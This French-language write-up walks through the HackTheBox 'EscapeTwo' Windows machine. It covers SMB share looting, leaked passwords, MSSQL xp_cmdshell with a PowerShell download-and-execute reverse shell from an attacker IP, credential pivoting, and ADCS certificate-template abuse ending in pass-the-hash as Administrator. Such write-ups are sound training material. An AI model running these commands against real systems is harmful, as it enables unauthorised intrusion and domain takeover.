---
description: >-
  EscapeTwo HackTheBox Easy Windows machine writeup covering SMB enumeration, Information Password Leakage (zip, Excel file), MSSQL (Microsoft SQL) exploitation RCE, and BloodHund enumeration, with practical commands, foothold analysis, and privilege escalation notes.
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# EscapeTwo HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/642" %}

{% hint style="warning" %}
**Skills:**

* SMB Enumeration
* Information Password Leakage (zip, Excel file)
* MSSQL (Microsoft SQL) Exploitation RCE
* BloodHund Enumeration
* WriteOwner CA\_SVC User \[Privilege Escalation]
{% endhint %}

Dans ce test de pénétration sur un environnement Windows, nous disposons des identifiants pour le compte suivant :

* username: `rose`
* password: `KxEPkKe6R8su`

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/{1C6BA14D-DD50-4D49-9B51-24A06653C7EA}.png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/{1C6BA14D-DD50-4D49-9B51-24A06653C7EA}.png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.11.51 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{1A179949-EA1B-449E-9AFF-760622D5C811}.png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard `(53,88,135,139,389,445,464,593,636,1433,3268,3269,5985,9389,47001,49664,49665,49666,49667,49685,49686,49689,49694,49716,49737,49804)`

<figure><img src="../../../.gitbook/assets/image (2719).png" alt=""><figcaption></figcaption></figure>

Scan de la version des ports avec Nmap:

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p53,88,135,139,389,445,464,593,636,1433,3268,3269,5985,9389,47001,49664,49665,49666,49667,49685,49686,49689,49694,49716,49737,49804 10.10.11.51 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2720).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2721).png" alt=""><figcaption></figcaption></figure>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP:

<figure><img src="../../../.gitbook/assets/image (2722).png" alt="" width="563"><figcaption></figcaption></figure>

### Port 445 - SMB

**Validation de l'utilisateur avec CrackMapExec**

Nous confirmons que l'utilisateur `rose` existe sur le contrôleur de domaine (DC) :

```bash
crackmapexec smb 10.10.11.51 -u 'rose' -p 'KxEPkKe6R8su'
```

<figure><img src="../../../.gitbook/assets/image (2723).png" alt=""><figcaption></figcaption></figure>

**Exploration des partages SMB**

Nous listons les partages accessibles avec la commande `--shares` :

```bash
crackmapexec smb 10.10.11.51 -u 'rose' -p 'KxEPkKe6R8su' --shares
```

**Résultat** : Deux dossiers intéressants sont visibles :

* `Users`
* `Accounting Department`

<figure><img src="../../../.gitbook/assets/image (2724).png" alt=""><figcaption></figcaption></figure>

**Connexion au partage SMB avec smbclient**

Nous accédons au dossier **Accounting Department** :

```bash
smbclient '//10.10.11.51/Accounting Department' -U rose
```

Dans ce répertoire, nous récupérons deux fichiers Excel :

```powershell
get accounting_2024.xlsx
get accounts.xlsx
```

<figure><img src="../../../.gitbook/assets/image (2726).png" alt=""><figcaption></figcaption></figure>

**Identification du format des fichiers**

Avec la commande `file`, nous déterminons que ces fichiers sont en réalité des archives ZIP.

<figure><img src="../../../.gitbook/assets/image (2727).png" alt=""><figcaption></figcaption></figure>

**Extraction des fichiers ZIP**

Nous décompressons les fichiers récupérés :

<figure><img src="../../../.gitbook/assets/image (2728).png" alt=""><figcaption></figcaption></figure>

**Recherche des informations sensibles**

Nous filtrons les fichiers extraits pour trouver des informations contenant le mot-clé **password** :

```bash
find . -type f -name "*.txt" -exec grep -iH "password" {} +
```

<figure><img src="../../../.gitbook/assets/image (2729).png" alt=""><figcaption></figcaption></figure>

**Résultat** : Un fichier nommé `shareStrings.xml` contient une liste d'utilisateurs et de mots de passe.

<img src="../../../.gitbook/assets/file.excalidraw (2).svg" alt="" class="gitbook-drawing">

<table><thead><tr><th width="141">First Name</th><th width="135">Last Name</th><th width="174">Email</th><th width="107">Username</th><th>Password</th></tr></thead><tbody><tr><td>Angela</td><td>Martin</td><td>angela@sequel.htb</td><td>angela</td><td>0fwz7Q4mSpurIt99</td></tr><tr><td>Oscar</td><td>Martinez</td><td>oscar@sequel.htb</td><td>oscar</td><td>86LxLBMgEWaKUnBG</td></tr><tr><td>Kevin</td><td>Malone</td><td>kevin@sequel.htb</td><td>kevin</td><td>Md9Wlq1E5bZnVDVo</td></tr><tr><td></td><td></td><td>sa@sequel.htb</td><td>sa</td><td>MSSQLP@ssw0rd!</td></tr></tbody></table>

**Test des identifiants avec CrackMapExec**

Nous utilisons les identifiants récupérés pour valider les comptes :

```bash
crackmapexec smb 10.10.11.51 -u 'angela' -p '0fwz7Q4mSpurIt99'
crackmapexec smb 10.10.11.51 -u 'oscar' -p '86LxLBMgEWaKUnBG'
crackmapexec smb 10.10.11.51 -u 'kevin' -p 'Md9Wlq1E5bZnVDVo'
crackmapexec smb 10.10.11.51 -u 'sa' -p 'MSSQLP@ssw0rd!'
```

**Résultat** : Seul l'utilisateur `oscar` est valide.

<figure><img src="../../../.gitbook/assets/image (2730).png" alt=""><figcaption></figcaption></figure>

## Exploitation MSSQL (Microsoft SQL)

**Port 1433 (MSSQL)**

Le port 1433 est ouvert, ce qui indique qu'un serveur Microsoft SQL est en écoute. Nous allons tester les connexions avec les différents utilisateurs récupérés précédemment.

<figure><img src="../../../.gitbook/assets/{5DAC77A9-4CF2-4701-A954-52F22B15CFB8}.png" alt=""><figcaption></figcaption></figure>

**Test de connexion MSSQL**

Nous utilisons `mssqlclient.py` pour tenter de nous connecter :

```bash
mssqlclient.py sequel.htb/angela@10.10.11.51
mssqlclient.py sequel.htb/oscar@10.10.11.51
mssqlclient.py sequel.htb/kevin@10.10.11.51
```

<figure><img src="../../../.gitbook/assets/image (2731).png" alt=""><figcaption></figcaption></figure>

**Résultat** : Seul l'utilisateur `sa` fonctionne.

```bash
mssqlclient.py sequel.htb/sa@10.10.11.51
```

<figure><img src="../../../.gitbook/assets/image (2732).png" alt=""><figcaption></figcaption></figure>

### Reverse Shell via MSSQL

**Activation de l'exécution des commandes**

Pour exécuter des commandes système, nous activons `xp_cmdshell` :

```sql
enable_xp_cmdshell
```

Nous testons ensuite avec une commande simple, comme `ipconfig` :

```sql
xp_cmdshell ipconfig
```

<figure><img src="../../../.gitbook/assets/image (2733).png" alt=""><figcaption></figcaption></figure>

**Préparation de l'écoute sur notre machine**

Nous lançons un écouteur sur le port 4444 :

```bash
rlwrap nc -nvlp 4444
```

**Téléchargement d'un script PowerShell**

Nous préparons un script PowerShell nommé `PS.ps1` qui inclut une commande de reverse shell. À la fin du script, nous ajoutons la ligne suivante :

{% embed url="https://raw.githubusercontent.com/samratashok/nishang/refs/heads/master/Shells/Invoke-PowerShellTcp.ps1" %}

À la fin du script, nous ajoutons la ligne suivante :

```bash
Invoke-PowerShellTcp -Reverse -IPAddress 10.10.14.30 -Port 4444
```

Nous hébergeons ce script sur un serveur web local :

```bash
python3 -m http.server 80
```

**Exécution du reverse shell**

Depuis le serveur MSSQL, nous exécutons la commande suivante pour télécharger et exécuter le script PowerShell :

```sql
xp_cmdshell powershell -NoP -NonI -Command "iex (New-Object Net.WebClient).DownloadString(''http://10.10.14.30/PS.ps1'')"
```

<figure><img src="../../../.gitbook/assets/image (2734).png" alt=""><figcaption></figcaption></figure>

## Pivoting User Ryan

**Découverte de nouveaux identifiants**

En explorant le système, nous découvrons un répertoire nommé **SQL2019** à la racine. À l'intérieur, nous trouvons les identifiants suivants :

* Username : `ryan`
* Password: `WqSZAF6CysDQbGb3`

<figure><img src="../../../.gitbook/assets/image (2735).png" alt=""><figcaption></figcaption></figure>

**Validation des identifiants avec CrackMapExec**

Nous vérifions si ces identifiants sont valides :

```bash
crackmapexec smb 10.10.11.51 -u 'sql_svc' -p 'WqSZAF6CysDQbGb3'
```

<figure><img src="../../../.gitbook/assets/{AD153988-E170-46EE-AF57-EF695FA69257}.png" alt=""><figcaption></figcaption></figure>

En explorant les répertoires partagés, nous identifions un utilisateur nommé `ryan`. Nous testons les mêmes identifiants que pour `sql_svc` :

<figure><img src="../../../.gitbook/assets/image (2736).png" alt=""><figcaption></figcaption></figure>

**Résultat** : Les identifiants fonctionnent également pour l'utilisateur `ryan`.

```bash
crackmapexec smb 10.10.11.51 -u 'ryan' -p 'WqSZAF6CysDQbGb3'
```

<figure><img src="../../../.gitbook/assets/{FD4F3BF9-C2FB-4408-9EFA-37C6CF9291E6}.png" alt=""><figcaption></figcaption></figure>

Evil-winrm

```bash
evil-winrm -i 10.10.11.51 -u 'ryan' -p 'WqSZAF6CysDQbGb3'
```

<figure><img src="../../../.gitbook/assets/image (2791).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (796).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation

### BloodHund-python Enumeration

Commande utilisée :

```bash
bloodhound-python -u "ryan" -p "WqSZAF6CysDQbGb3" -d sequel.htb -ns 10.10.11.51 -c All
```

<figure><img src="../../../.gitbook/assets/image (2787).png" alt=""><figcaption></figcaption></figure>

## WriteOwner:

**Observation :**\
L'utilisateur **Ryan** possède l'autorisation `WriteOwner` sur le compte **CA\_SVC**, qui est également l'émetteur du certificat. Cela signifie que nous pouvons modifier le propriétaire du compte **CA\_SVC** pour y associer **Ryan**.

<figure><img src="../../../.gitbook/assets/image (2788).png" alt=""><figcaption></figcaption></figure>

### Prise de contrôle de CA\_SVC avec BloodyAD

#### Changement du propriétaire du compte

{% code overflow="wrap" %}
```bash
bloodyAD --host '10.10.11.51' -d 'sequel.htb' -u 'ryan' -p 'WqSZAF6CysDQbGb3' set owner 'ca_svc' 'ryan'
```
{% endcode %}

La commande utilise BloodyAD pour modifier le propriétaire de **CA\_SVC** et le définir sur **Ryan**. En tant que propriétaire, **Ryan** peut maintenant modifier les autorisations associées au compte.

### Modification des permissions avec Dacledit

#### Accorder des permissions complètes à Ryan

{% code overflow="wrap" %}
```bash
dacledit.py -action write -rights FullControl -principal ryan -target ca_svc sequel.htb/ryan:WqSZAF6CysDQbGb3
```
{% endcode %}

Cette commande modifie la **DACL** (Discretionary Access Control List) du compte **CA\_SVC** pour accorder un contrôle total à **Ryan**. Cela permet à Ryan de réinitialiser le mot de passe ou de manipuler les clés d'authentification.

<figure><img src="../../../.gitbook/assets/image (2795).png" alt=""><figcaption></figcaption></figure>

### Extraction des informations d'identification fantômes (Shadow Credentials)

#### Générer et récupérer l'empreinte NT hash

{% code overflow="wrap" %}
```bash
certipy shadow auto -u 'ryan@sequel.htb' -p "WqSZAF6CysDQbGb3" -account 'ca_svc' -dc-ip '10.10.11.51' -target dc01.sequel.htb -ns 10.10.11.51
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (2793).png" alt=""><figcaption></figcaption></figure>

NT hash pour **CA\_SVC** : `3b181b914e7a9d5508ea1e20bc2b7fce`

La commande **Certipy** génère une clé d'identification pour **CA\_SVC**, activant l'authentification basée sur un certificat. Un fichier `.ccache` est également généré, ce qui facilite des attaques basées sur Kerberos.

### Modification du modèle de certificat

#### Ajuster le modèle DunderMifflinAuthentication

{% code overflow="wrap" %}
```bash
KRB5CCNAME=$PWD/ca_svc.ccache certipy template  -k -template DunderMifflinAuthentication  -target dc01.sequel.htb -dc-ip 10.10.11.51
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (2794).png" alt=""><figcaption></figcaption></figure>

Cette commande modifie le modèle de certificat **DunderMifflinAuthentication** pour qu’il permette l’émission de certificats avec des privilèges élevés.

### Émission d’un certificat pour l’administrateur

#### Demande d’un certificat pour impersonation

{% code overflow="wrap" %}
```bash
certipy req -u ca_svc -hashes '3b181b914e7a9d5508ea1e20bc2b7fce' -ca sequel-DC01-CA -target dc01.sequel.htb -dc-ip 10.10.11.51 -template DunderMifflinAuthentication -upn Administrator@sequel.htb -ns 10.10.11.51 -dns 10.10.11.51
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (2796).png" alt=""><figcaption></figcaption></figure>

Cette commande demande un certificat au nom de l’Administrateur (`Administrator@sequel.htb`), permettant d’usurper l’identité de ce compte.

### Authentification en tant qu’Administrateur

#### Utilisation du certificat pour s’authentifier

```bash
certipy auth -pfx administrator_10.pfx -dc-ip 10.10.11.51
```

<figure><img src="../../../.gitbook/assets/image (2797).png" alt=""><figcaption></figcaption></figure>

**NTLMv2 Hash :** `7a8d4e04986afa8ed4060f75e5a0b3ff`

```bash
 evil-winrm -i 10.10.11.51 -u administrator -H "7a8d4e04986afa8ed4060f75e5a0b3ff"
```

<figure><img src="../../../.gitbook/assets/image (2798).png" alt=""><figcaption></figcaption></figure>

Cette commande s’authentifie en tant qu’Administrateur grâce au certificat obtenu précédemment et récupère le hash NTLM.

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (2799).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2800).png" alt="" width="500"><figcaption></figcaption></figure>
